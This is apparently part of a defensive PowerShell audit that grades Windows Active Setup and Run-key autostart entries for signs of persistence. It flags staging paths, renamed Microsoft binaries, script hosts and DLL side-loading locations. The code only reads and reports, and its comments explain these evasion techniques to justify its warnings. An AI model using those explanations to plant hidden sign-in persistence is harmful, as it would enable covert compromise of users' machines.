        if ($acct.Ok) { $skip = [string]$acct.Log }
    }
    if (Test-StagingText $x $skip) {
        # CRITICAL whatever the program is; the resolved program only decides
        # whether the line says "runs" or "hands".
        $ft = Get-FirstToken $x
        $stg = @(@($r.Tried) | Where-Object { Test-StagingText $_ })
        # The program is a local file that exists: its times go on the "when:"
        # line, which a reader needs to place a staged program in time.
        if ($r.Shape -eq 'found' -and (Test-StagingText $p)) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = $p; Line = "[CRITICAL] $lf runs $pv from a staging path ${tail}: $s $tech" } }
        if ($r.Shape -eq 'notfound' -and $stg.Count) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $lf runs $(Get-CleanText ([string]$stg[0])) from a staging path $tail -- the file is not there yet: $s $tech" } }
        if (Test-StagingText $ft) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $lf runs $(Get-CleanText $ft) from a staging path ${tail}: $s $tech" } }
        $to = Get-WinLeaf ($ft.Replace('/', '\'))
        if ($r.Shape -eq 'found') { $to = Get-AsciiFold (Get-WinLeaf $p) }
        return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $lf hands a file in a staging path to $(Get-CleanText $to) ${tail}: $s $tech" }
    }
    if ($r.Shape -eq 'none') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf names no file this check could resolve: $s -- read it by hand $tech." } }
    if ($r.Shape -eq 'notlocal') {
        if ($null -ne $f -and $f.State -eq 'reparse') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf names a program whose path runs through a link or a placeholder ($(Get-CleanText ([string]$f.Link))) -- not followed and not opened by this audit; what is behind it runs ${tail}: $s $tech." } }
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf names a program that is not a plain file on a local fixed drive ($pv) -- not opened by this audit; it would run from there ${tail}: $s $tech." }
    }
    if ($r.Shape -eq 'relative') {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf names a program by a relative path ($pv): where that lands depends on the folder Windows starts the command in, which this check cannot know: $s -- read it by hand $tech." }
    }
    if ($r.Shape -eq 'notfound') {
        $tried = @($r.Tried)
        if ($r.Bare) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf names a program without its folder ($(Get-CleanText (Get-FirstToken $x))), and this account's search path does not hold it: a file by that name on a user's search path would run ${tail}: $s $tech." } }
        $named = Get-CleanText ([string]$r.Named)
        $stg = @($tried | Where-Object { Test-StagingText $_ })
        if ($stg.Count) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $lf runs $(Get-CleanText ([string]$stg[0])) from a staging path $tail -- the file is not there yet: $s $tech" } }
        if (([string]$r.Unsure).Length -gt 0) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label names $named, which is not on disk, and the line can also be read as $(Get-CleanText ([string]$r.Unsure)), which this check does not take for the program -- so it cannot say that nothing runs: $s $tech." } }
        if ($r.Truncated) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label names $named, which is not on disk, and the line has more words than this check reads as a path ($($script:MaxTries)), so it cannot say that nothing runs: $s $tech." } }
        $outside = @($tried | Where-Object { -not (Test-AdminOnlyPath $_ $SystemRoot) })
        if ($tried.Count -eq 0 -or $outside.Count) {
            $where = $named
            if ($outside.Count) { $where = Get-CleanText ([string]$outside[0]) }
            return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label names $where, which is not on disk, in a folder a standard user may be able to write to: a file placed there later runs $tail -- a left-behind entry, or one waiting for its file: $s $tech." }
        }
        return @{ Sev = 'OK'; Tier = 'listed'; File = ''; Line = "[INFO] $label names $named, which is not on disk -- a stale entry under a folder that by its name only an administrator can write (its permissions were not read): Windows' attempt fails and nothing runs. ($s)" }
    }
    if (Test-StagingText $p) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $lf runs $pv from a staging path ${tail}: $s $tech" } }
    if (-not $perUserOk -and ((Test-PerUserText $p $pu) -or (Test-PerUserText (Get-FirstToken $x) $pu))) {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf names a program inside each user's own profile ($pv on this account): what runs $tail is whatever each user has there, and this audit sees only its own account's copy: $s $tech." }
    }
    if (([string]$r.Twin).Length -gt 0) {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf names a program without its folder, and Windows holds that name twice ($pv and $(Get-CleanText ([string]$r.Twin))): which one runs depends on the program that starts the command -- read both: $s $tech." }
    }
    $leaf = Get-AsciiFold (Get-WinLeaf $p)
    $lv = Get-CleanText $leaf
    if (Test-InList ([regex]::Match($leaf, '\.[^.]*\z').Value) $script:ScriptExt) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs a script file ${tail}: $s -- read what it runs $tech." } }
    $st = [string]$f.State
    if ($st -eq 'unread') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label names $pv, whose file could not be read ($(Get-CleanText ([string]$f.Why))) -- not graded: $s $tech." } }
    if ($st -eq 'unverified') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $label runs $pv $tail, and its signature could not be verified ($(Get-CleanText ([string]$f.Why))): $s $tech." } }
    if ($st -ne 'signed') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $label runs $pv $tail, and it is not validly signed ($($f.Status)): $s $tech." } }
    $cn = Get-CleanText ([string]$f.CN)
    if ($cls.Renamed) {
        if (Test-MicrosoftSigner ([string]$f.CN)) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs $pv, which is Microsoft's $(Get-CleanText ([string]$cls.Original)) under another name, ${tail}: $s -- a system program under a borrowed name is how its own name is kept out of sight $tech." } }
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs $pv (signed by $cn), which sits where Chrome's own installer belongs but was built as '$(Get-CleanText ([string]$cls.Original))', ${tail}: $s -- read what it is $tech." }
    }
    # The line found a program, and an earlier reading of the same line names
    # something else that may be there. CreateProcess takes the one found
    # here; how Windows starts a StubPath is not measured.
    if (([string]$r.Unsure).Length -gt 0) {
        $what = 'a path this audit may not open'
        if ($r.UnsureIsFile) { $what = 'a file that is there' }
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs $pv by one reading of the line, but an earlier reading of it names $what ($(Get-CleanText ([string]$r.Unsure))): which one runs $tail depends on how Windows reads the line -- read both: $s $tech." }
    }
    # Written with its full path -- drive, folders, extension -- and found at
    # its first reading: only then is there one file this line can mean.
    $plain = (($r.Quoted -or $r.At -eq 0) -and [bool]$r.Full)
    # A source's own measured table: the program at its exact place, built
    # under its own name, signed under the signer's whole name, handed exactly
    # its own arguments. A row whose file carries no built-in name cannot show
    # which program it is, so it lists the line instead of clearing it.
    foreach ($kr in $srcKnown) {
        if (-not $plain) { break }
        if (-not (Test-Same (Get-AsciiFold (Get-NormalWinPath $p)) (Get-AsciiFold (Join-WinPath $SystemRoot ([string]$kr.Rel))))) { continue }
        if (-not (Test-Same ([string]$f.CN) ([string]$kr.Signer))) { continue }
        if (-not (Test-Same (Get-AsciiFold (([string]$r.Rest).Trim(' ', "`t"))) (Get-AsciiFold ([string]$kr.Args)))) { continue }
        $korig = Get-BuiltName $f
        if (([string]$kr.Orig).Length -eq 0) {
            if ($korig.Length -eq 0) { return @{ Sev = 'OK'; Tier = 'listed'; File = $p; Line = "[INFO] $label runs $pv (signed by $cn) from the place a clean Windows keeps it, but the file carries no built-in name, so which program it is cannot be shown: listed, not cleared <- $s" } }
            continue
        }
        if (Test-Same (Get-AsciiFold $korig) (Get-AsciiFold ([string]$kr.Orig))) { return @{ Sev = 'OK'; Tier = 'known'; File = $p; Line = "[OK] ${label}: $pv (signed by $cn) <- $s" } }
    }
    # Active Setup's stock programs (ie4uinit, rundll32, regsvr32, msiexec,
    # Edge's and Chrome's setup) are known only to Active Setup's table: from
    # a source with a table of its own they are graded like any other
    # Microsoft program, or any other vendor's.
    if (-not $ownTable -and $null -ne $cls -and (Test-Starts ([string]$cls.Kind) 'stock-')) {
        if (Test-MicrosoftSigner ([string]$f.CN)) { $cls.Kind = 'ms-other' } else { $cls.Kind = 'vendor' }
    }
    if ($cls.Kind -eq 'scripthost') {
        # `cmd /D /C start <full path>.exe ...` runs that program: grade it
        # as the whole line. Only that shape (with /D: without it cmd first
        # runs whatever its AutoRun value holds) -- Microsoft's own cmd.exe in
        # its own folder, written with its full path, a full path with its
        # .exe and nothing in it cmd splits a name on, a file that exists,
        # nothing cmd would expand or chain, and once. Any other `start` is
        # found by cmd's own rules (.COM before .EXE, file associations),
        # not these.
        if ($Depth -eq 0 -and $plain -and $cls.Sure -and (Test-Same $leaf 'cmd.exe') -and $x -cnotmatch '[&|<>^%!"()@]') {
            $rest = [string]$r.Rest
            $c = [regex]::Match((Get-AsciiFold $rest), '^[ \t]*/d[ \t]+/c[ \t]+start[ \t]+([a-z]:\\[^ \t,;=]*\.exe)((?:[ \t].*)?)\z')
            if ($c.Success) {
                # Cut from the text as written (folding keeps positions).
                $innerPath = $rest.Substring($c.Groups[1].Index, $c.Groups[1].Length)
                $innerArgs = $rest.Substring($c.Groups[2].Index, $c.Groups[2].Length)
                $inner = Get-FileFacts $innerPath $Probe $DriveKind
                if (Test-Present $inner) {
                    return (Get-StubGrade -Component $Component -Stub ($innerPath + $innerArgs) -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive -Shown $s -Depth 1 -Source $Source)
                }
            }
        }
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs a script host ${tail}: $s -- read what it runs $tech." }
    }
    if ($cls.Kind -eq 'interpreter') {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs a script host ($lv, an interpreter) ${tail}: $s -- read what it runs $tech." }
    }
    if ($cls.Kind -eq 'ms-other') {
        # A Run entry may name one of Microsoft's applications (Edge, OneDrive,
        # Teams), which are signed "Microsoft Corporation" and live outside the
        # Windows folder: handed nothing but plain switches, from an
        # administrator's folder or this account's own AppData, it is listed.
        # Windows' own programs are signed "Microsoft Windows" and belong in
        # the Windows folder: one anywhere else, or a Microsoft program
        # anywhere under the Windows folder that this check does not know, is
        # a system file moved -- the setup for loading a file placed beside it
        # -- and stays named, whatever it is handed. (Measured: the first draft
        # let System32\wbem\ie4uinit.exe, Windows\Help\unregmp2.exe and a
        # Microsoft Windows program under Program Files\Acme read [INFO].)
        $underWin = Test-Starts (Get-AsciiFold (Get-NormalWinPath $p)) ((Get-AsciiFold $SystemRoot).TrimEnd('\') + '\')
        # Built under the name it carries (a copy of PowerShell 7 or MSBuild
        # under another name is not "one of Microsoft's applications"), and
        # not one that runs what it is pointed at.
        $built = Get-BuiltName $f
        $mayList = ((Test-Same $built $leaf) -and -not (Test-InList $leaf $script:RunNotListed))
        if ($msListed -and $mayList -and (Test-Same ([string]$f.CN) 'Microsoft Corporation') -and -not $underWin -and ((Test-AdminOnlyPath $p $SystemRoot) -or ($perUserOk -and (Test-OwnAppData $p $ownProfile))) -and (Get-NonPlainSwitch ([string]$r.Rest)).Length -eq 0) {
            return @{ Sev = 'OK'; Tier = 'listed'; File = $p; Line = "[INFO] $label runs $pv (signed by $cn), one of Microsoft's applications outside the Windows folder, handed nothing but plain switches: this check judged its signature and its arguments, not what it does <- $s" }
        }
        # Where only the built-in name or the arguments kept it off the list,
        # say which, so the line can be read without this file.
        if ($msListed -and (Test-Same ([string]$f.CN) 'Microsoft Corporation') -and -not $underWin -and ((Test-AdminOnlyPath $p $SystemRoot) -or ($perUserOk -and (Test-OwnAppData $p $ownProfile))) -and -not (Test-InList $leaf $script:RunNotListed)) {
            if ($built.Length -gt 0 -and -not (Test-Same $built $leaf)) {
                return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs $pv (signed by $cn), which was built as '$(Get-CleanText $built)', not under the name it carries, ${tail}: $s -- a Microsoft program under another name is not listed; read what it is $tech." }
            }
            $argBad = Get-NonPlainSwitch ([string]$r.Rest)
            if ($argBad.Length -gt 0) {
                return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv (signed by $cn) something this check cannot account for ($(Get-CleanText $argBad)) ${tail}: $s -- a signature says who made a program, not what it is told to do; check that this is software you installed $tech." }
            }
        }
        $where = ''
        if (-not (Test-AdminOnlyPath $p $SystemRoot)) { $where = " It sits in a folder a standard user may be able to write to, where a system file copied to load what lies beside it would be." }
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs $pv, a Microsoft program this check knows no $use for, ${tail}: $s -- read what it does; its signature says who made the program, not what it is told to do.$where $tech." }
    }
    if ($cls.Kind -eq 'vendor') {
        # A signed program in a folder a standard user may write to can be
        # replaced, or made to load a file placed beside it (DLL
        # side-loading): the signature covers the program as it is today,
        # not what lies next to it.
        if (-not (Test-AdminOnlyPath $p $SystemRoot) -and -not ($perUserOk -and (Test-OwnAppData $p $ownProfile))) {
            return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs $pv (signed by $cn) from a folder a standard user may be able to write to, ${tail}: $s -- anyone who can write there can replace the program or place a file beside it for it to load, so check that this is software you installed $tech." }
        }
        # This check does not know the program, so it cannot tell what a
        # path, a number, an address or a quoted string handed to it is for.
        $bad = Get-UnaccountedVendorArg ([string]$r.Rest)
        if ($switchesOnly) { $bad = Get-NonPlainSwitch ([string]$r.Rest) }
        if ($bad.Length -gt 0) {
            return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv (signed by $cn) something this check cannot account for ($(Get-CleanText $bad)) ${tail}: $s -- a signature says who made a program, not what it is told to do; check that this is software you installed $tech." }
        }
        # Listed, not cleared: the signature says who made it, and it is
        # handed nothing but plain switches. What the program itself does is
        # not something this check knows.
        return @{ Sev = 'OK'; Tier = 'listed'; File = $p; Line = "[INFO] $label runs $pv (signed by $cn), another vendor's program handed nothing but plain switches: this check judged its signature and its arguments, not what it does <- $s" }
    }
    # A known setup program at its own location: every argument is accounted
    # for, or the line is named.
    if (-not $acct.Ok) {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv something this check cannot account for ($(Get-CleanText ([string]$acct.Why))) ${tail}: $s -- read what it is $tech." }
    }
    $hostDir = $p.Substring(0, [Math]::Max(0, (Get-LastIndexOf $p '\')))
    $known = ([bool]$acct.Known -and [bool]$cls.Sure -and $plain)
    $shownTarget = $pv; $shownCN = $cn; $first = $true; $stale = ''; $detail = ''; $loaded = 0
    foreach ($h in @($acct.Files)) {
        $g = Get-HandedFacts -Text ([string]$h.Text) -Dll ([bool]$h.Dll) -HostDir $hostDir -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot
        $gp = Get-CleanText ([string]$g.RealPath)
        if ($g.State -eq 'relative') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a relative path ($gp) that this check cannot place: $s -- read it by hand $tech." } }
        if ($g.State -eq 'unplaced') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf names $gp for $lv without its folder, and this account's search path does not hold it: a file by that name placed on the search path would be loaded ${tail}: $s $tech." } }
        if ($g.State -eq 'notlocal' -or $g.State -eq 'reparse') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a path that is not a plain file on a local fixed drive, or that runs through a link ($gp) -- not opened by this audit; what is there is used ${tail}: $s $tech." } }
        if (Test-StagingText ([string]$g.RealPath)) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = $p; Line = "[CRITICAL] $lf hands a file in a staging path ($gp) to $lv ${tail}: $s $tech" } }
        if ((Test-PerUserText ([string]$h.Text) $pu) -or (Test-PerUserText ([string]$g.RealPath) $pu)) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a file inside each user's own profile ($gp on this account): what is used $tail is whatever each user has there, and this audit sees only its own account's copy: $s $tech." } }
        if ($g.State -eq 'dir') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a folder where a file belongs ($gp): $s -- read it by hand $tech." } }
        if ($g.State -eq 'absent') {
            if (Test-AdminOnlyPath ([string]$g.RealPath) $SystemRoot) { if ($stale.Length -eq 0) { $stale = $gp }; continue }
            return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a file that is not there ($gp), in a folder a standard user may be able to write to: a file placed there later is used ${tail}: $s $tech." }
        }
        if ($g.State -eq 'unread') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a file that could not be read (${gp}: $(Get-CleanText ([string]$g.Why))) -- not graded: $s $tech." } }
        if ($g.State -ne 'signed') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a file that is not validly signed ($gp) ${tail}: $s $tech." } }
        $gcn = Get-CleanText ([string]$g.CN)
        if (-not (Test-AdminOnlyPath ([string]$g.RealPath) $SystemRoot)) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a file (signed by $gcn) in a folder a standard user may be able to write to ($gp) ${tail}: $s -- anyone who can write there can replace it or place a file beside it for it to load, so check that this is software you installed $tech." } }
        # A Microsoft file under another name than the one it was built
        # with: scrobj.dll as helper.dll is still scrobj.dll.
        $gleaf = Get-AsciiFold (Get-WinLeaf ([string]$g.RealPath))
        $gorig = Get-BuiltName $g
        $gms = Test-MicrosoftSigner ([string]$g.CN)
        if ($gms -and $gorig.Length -gt 0 -and -not (Test-Same $gorig $gleaf)) {
            return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv $gp, which is Microsoft's $(Get-CleanText $gorig) under another name, ${tail}: $s -- a system file under a borrowed name is how its own name is kept out of sight $tech." }
        }
        # A known line names Microsoft's own DLL of that name, in System32 or
        # SysWOW64. The same names on another file are another line -- and
        # with text after the entry point, one this check cannot account for.
        if ($h.Dll -and -not ($gms -and $gorig.Length -gt 0 -and (Test-InSystemDir ([string]$g.RealPath) $SystemRoot))) {
            if ($h.Must) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv something this check cannot account for (text or a value handed to $gp, which is not Windows' own file of that name) ${tail}: $s -- read what it is $tech." } }
            $known = $false
        }
        $loaded++
        if ($first) { $first = $false; $detail = ", handing it $gp (signed by $gcn)"; if ($h.Dll) { $shownTarget = $gp; $shownCN = $gcn } }
    }
    # "Nothing runs" only when NOTHING it was handed is there.
    if ($stale.Length -gt 0 -and $loaded -eq 0) { return @{ Sev = 'OK'; Tier = 'listed'; File = ''; Line = "[INFO] $label names $stale, which is not on disk -- a stale entry under a folder that by its name only an administrator can write (its permissions were not read): Windows' attempt fails and nothing runs. ($s)" } }
    if ($stale.Length -gt 0) { $detail = $detail + "; $stale, which it also names, is not on disk" }
    if ($acct.ByCode) { return @{ Sev = 'OK'; Tier = 'listed'; File = $p; Line = "[INFO] $label runs msiexec.exe on a package named by its product code ${tail}: $s -- msiexec.exe is validly signed (by $cn); the installed package that code names is not traced by this check." } }
    $how = ''
    if (-not $plain) { $how = ' The program is not written with its full path in one unambiguous piece, so which file runs depends on how Windows reads the line.' }
    if ($known) { return @{ Sev = 'OK'; Tier = 'known'; File = $p; Line = "[OK] ${label}: $shownTarget (signed by $shownCN) <- $s" } }
    # Validly signed all the way down, and nothing after it that could carry
    # a payload -- but not a line Windows, Edge or Chrome is known to keep.
    return @{ Sev = 'OK'; Tier = 'listed'; File = $p; Line = "[INFO] $label runs $pv (signed by $cn)$detail -- validly signed, but not a line this check has on record for ${onRecord}: listed, not cleared.$how <- $s" }
}

# PURE. One Active Setup entry: its value kind, its switch, its grade. An
# entry Windows does not run now (a DWORD IsInstalled of 0) is graded all
# the same: a switched-off command that would be raised is evidence in
# itself, and one registry write away from running.
function Get-StubVerdict {
    param([string]$Component, [string]$Stub, [string]$IsInstalled, [string]$Kind = 'String',
          [scriptblock]$Probe, [scriptblock]$DriveKind, [scriptblock]$Which,
          [string]$SystemRoot = $env:SystemRoot, [string]$SystemDrive = '')
    $label = "Active Setup '$Component'"
    if ($Kind.Length -gt 0 -and -not (Test-InList $Kind @('String', 'ExpandString'))) {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label StubPath is not text: the value is stored as $Kind, which no setup program writes there -- read it by hand (T1547.014)." }
    }
    $g = Get-StubGrade -Component $Component -Stub $Stub -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive
    if (-not (Test-Same ([string]$IsInstalled) '0')) { return $g }
    $s = Get-CleanText (([string]$Stub).Trim(' ', "`t", "`r", "`n"))
    if ($s.Length -gt 300) { $s = $s.Substring(0, 300) + '...' }
    if ($g.Sev -eq 'OK') { return @{ Sev = 'OK'; Tier = 'off'; File = ''; Line = "[INFO] $label is switched off (IsInstalled=0), so Windows does not run it: $s" } }
    $inner = ([string]$g.Line) -creplace '^\[(?:WARNING|CRITICAL)\] ', ''
    return @{ Sev = 'WARNING'; Tier = 'raised'; File = [string]$g.File; Line = "[WARNING] $label StubPath is switched off (IsInstalled=0), so Windows does not run it now -- but the command it holds would be raised if it were switched on, and one registry change does that. As it would read: $inner" }
}

# PURE. All Installed Components roots. $Roots: @( @{ Root; Required; State =
# ok|nokey|unreadable; Error; Unread = @(names); More (component keys not
# opened); Entries = @( @{ Key; Name; Stub; StubKind; IsInstalled } ) } ).
function Get-ActiveSetupReport {
    param([object[]]$Roots, [scriptblock]$Probe, [scriptblock]$DriveKind, [scriptblock]$Which, [string]$SystemRoot = $env:SystemRoot, [string]$SystemDrive = '')
    $lines = New-Object System.Collections.Generic.List[string]
    $sev = 'OK'; $gap = 'OK'; $n = 0
    $tiers = @{ known = 0; listed = 0; off = 0 }
    $hits = New-Object System.Collections.Generic.List[object]
    foreach ($r in @($Roots)) {
        if ($r.State -eq 'nokey') {
            if ($r.Required) { $lines.Add("[WARNING] Active Setup check NOT performed -- $($r.Root) is not there. Every Windows has it, so the read did not reach the real key; a command run at each user's sign-in would go unseen (T1547.014)."); $gap = 'WARNING' }
            continue
        }
        if ($r.State -eq 'unreadable') {
            $lines.Add("[WARNING] Active Setup check NOT performed -- $($r.Root) could not be read ($($r.Error)), so a command run at each user's sign-in would go unseen (T1547.014).")
            $gap = 'WARNING'; continue
        }
        $u = @($r.Unread | Where-Object { $_ } | ForEach-Object { Get-CleanText ([string]$_) })
        if ($u.Count) {
            $lines.Add(("[WARNING] Active Setup check NOT performed for {0} component(s) under {1} that could not be read: {2} -- a StubPath there cannot be audited, and a restricted key is how one would be hidden (T1547.014)." -f $u.Count, $r.Root, (($u | Select-Object -First 20) -join ', ')))
            $gap = 'WARNING'
        }
        $seen = 0
        foreach ($e in @($r.Entries)) {
            $kind = [string]$e.StubKind
            if ($kind.Length -eq 0) { $kind = 'String' }
            if ((Test-InList $kind @('String', 'ExpandString')) -and ([string]$e.Stub).Trim(' ', "`t", "`r", "`n").Length -eq 0) { continue }
            $seen++
            if ($seen -gt $script:MaxEntries) { continue }
            $n++
            # A component's key and name are chosen by whoever wrote the
            # entry: one line, plain ASCII, and no apostrophe to end the
            # quoted label early.
            $comp = Get-CleanText ([string]$e.Key)
            if (([string]$e.Name).Length -gt 0) { $comp = "$comp ($(Get-CleanText ([string]$e.Name)))" }
            $comp = $comp.Replace("'", '')
            if ($comp.Length -gt 160) { $comp = $comp.Substring(0, 160) + '...' }
            # A fault inside this check must never read as a clean line, or
            # as no line: it is named on the entry it happened on.
            $x = $null; $fault = ''
            try { $x = Get-StubVerdict -Component $comp -Stub ([string]$e.Stub) -IsInstalled ([string]$e.IsInstalled) -Kind $kind -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive }
            catch { $x = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
            if (-not ($x -is [hashtable]) -or ([string]$x.Line).Length -eq 0 -or -not (Test-InList ([string]$x.Sev) @('OK', 'WARNING', 'CRITICAL'))) {
                if ($fault.Length -eq 0) { $fault = 'it gave no verdict' }
                $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] Active Setup '$comp' StubPath could not be graded -- this check failed on it ($(Get-CleanText $fault)); read the entry by hand (T1547.014)." }
            }
            $lines.Add($x.Line)
            if ($x.Sev -ne 'OK') { $sev = Get-MaxSev $sev $x.Sev; $hits.Add(@{ Key = (Join-WinPath ([string]$r.Root) ([string]$e.Key)); KeyName = [string]$e.Key; Root = [string]$r.Root; File = [string]$x.File }) }
            else { $tiers[[string]$x.Tier] = [int]$tiers[[string]$x.Tier] + 1 }
        }
        $more = ($seen - [Math]::Min($seen, $script:MaxEntries)) + [int]$r.More
        if ($more -gt 0) {
            $lines.Add(("[WARNING] Active Setup check NOT performed for {0} component(s) under {1}: only the first {2} StubPath commands were graded, and no Windows holds that many (T1547.014)." -f $more, $r.Root, $script:MaxEntries))
            $gap = 'WARNING'
        }
    }
    $cp = Get-CodePointNote @($lines.ToArray())
    if ($cp.Length -gt 0) { $lines.Add($cp) }
    if ($sev -eq 'OK' -and $gap -eq 'OK') {
        if ($n -eq 0) { $lines.Add("[INFO] Active Setup: no StubPath command was found. Windows normally keeps several; nothing runs from here.") }
        else { $lines.Add("[OK] Active Setup: $n StubPath command(s) graded, none raised -- $($tiers.known) known to Windows, Edge or Chrome, $($tiers.listed) listed and not cleared (the [INFO] lines above), $($tiers.off) switched off.") }
    }
    return @{ Lines = @($lines.ToArray()); Sev = $sev; Gap = $gap; Hits = @($hits.ToArray()) }
}

# PURE. The Run and RunOnce values the live half read. $Keys: @( @{ Key
# (shown, e.g. HKCU\...\Run); Hive = HKCU|HKLM; Once; State =
# ok|nokey|denied|unreadable; Error; Values = @( @{ Name; Raw; Kind } ) } ).
# Each value is graded by Get-StubGrade with Run's own words and rules. A key
# that could not be read is a raised gap -- a counted deferral only when a
# standard-user token was refused an HKLM key, where the token explains it.
function Get-RunReport {
    param([object[]]$Keys, [scriptblock]$Probe, [scriptblock]$DriveKind, [scriptblock]$Which, [string]$SystemRoot = $env:SystemRoot,
          [string]$SystemDrive = '', [string]$ProfileRoot = '', [bool]$Elevated = $true, [object[]]$Own = @())
    # $Own: this audit's own entries, @{ Hive; Once; Name; Raws } -- the
    # RunOnce value the bats write so an interrupted run starts again. Only
    # that exact name AND one of those exact commands, in that exact key, is
    # the audit's; a value that merely borrows the name is graded like any
    # other.
    $lines = New-Object System.Collections.Generic.List[string]
    $sev = 'OK'; $gap = 'OK'; $deferred = 0; $n = 0
    $tiers = @{ known = 0; listed = 0; own = 0 }
    $hits = New-Object System.Collections.Generic.List[object]
    foreach ($k in @($Keys)) {
        $kn = Get-CleanText ([string]$k.Key)
        $hklm = Test-Same ([string]$k.Hive) 'HKLM'
        if ($k.State -eq 'nokey') { continue }
        if (-not (Test-Same ([string]$k.State) 'ok')) {
            if ((Test-Same ([string]$k.State) 'denied') -and -not $Elevated -and $hklm) {
                $lines.Add("[DEFERRED - ADMIN REQUIRED] Run keys: $kn could not be read from this standard-user token; an audit run as administrator reads it.")
                $deferred++; continue
            }
            $lines.Add("[WARNING] Run-key check NOT performed -- $kn could not be read ($(Get-CleanText ([string]$k.Error))), so a command started at sign-in from there would go unseen (T1547.001).")
            $gap = 'WARNING'; continue
        }
        $seen = 0
        foreach ($v in @($k.Values)) {
            $kind = [string]$v.Kind
            if ($kind.Length -eq 0) { $kind = 'String' }
            $raw = [string]$v.Raw
            if ((Test-InList $kind @('String', 'ExpandString')) -and $raw.Trim(' ', "`t", "`r", "`n").Length -eq 0) { continue }
            $seen++
            if ($seen -gt $script:MaxEntries) { continue }
            $n++
            # A value's name is chosen by whoever wrote it: one line, plain
            # ASCII, no apostrophe to end the quoted label early.
            $name = (Get-CleanText ([string]$v.Name)).Replace("'", '')
            if ($name.Length -eq 0) { $name = '(Default)' }
            if ($name.Length -gt 120) { $name = $name.Substring(0, 120) + '...' }
            $label = "Run value '$name' in $kn"
            $tail = "at this account's sign-in"
            if ($hklm) { $tail = "at every user's sign-in" }
            # Microsoft ("Run and RunOnce Registry Keys"; KB 2021405): RunOnce
            # runs only when a member of the Administrators group signs in.
            if ($k.Once -and $hklm) { $tail = 'once, at the next sign-in by an administrator' }
            elseif ($k.Once) { $tail = "once, at this account's next sign-in as an administrator" }
            $x = $null; $fault = ''
            $isOwn = $false
            foreach ($ow in @($Own)) {
                if ((Test-Same ([string]$ow.Hive) ([string]$k.Hive)) -and (Test-Same ([string][bool]$ow.Once) ([string][bool]$k.Once)) -and (Test-Same ([string]$ow.Name) ([string]$v.Name)) -and (Test-Same $kind 'String') -and (Test-InList $raw @($ow.Raws))) { $isOwn = $true }
            }
            # A %variable% this check does not fill in, and a plain-text value
            # (REG_SZ) holding one: what Windows starts is not something this
            # check can tell, so it grades neither reading.
